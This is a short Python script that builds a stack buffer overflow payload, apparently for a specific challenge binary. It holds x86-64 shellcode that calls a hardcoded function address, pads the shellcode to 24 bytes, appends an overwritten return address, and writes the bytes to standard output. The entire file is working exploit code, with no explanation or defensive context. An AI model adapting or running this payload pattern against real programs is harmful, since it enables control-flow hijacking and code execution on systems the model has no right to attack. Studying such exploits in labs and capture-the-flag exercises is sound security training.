#!/usr/bin/env python3
import struct
import sys

shellcode = (
    b"\xbf\x04\x00\x00\x00"
    b"\x48\xb8\x87\x1a\x40\x00\x00\x00\x00\x00"
    b"\xff\xd0"
    b"\x5d"
    b"\xc3"
)

payload = shellcode.ljust(24, b"A")
payload += struct.pack("<Q", 0x721000800FD0)

sys.stdout.buffer.write(payload)
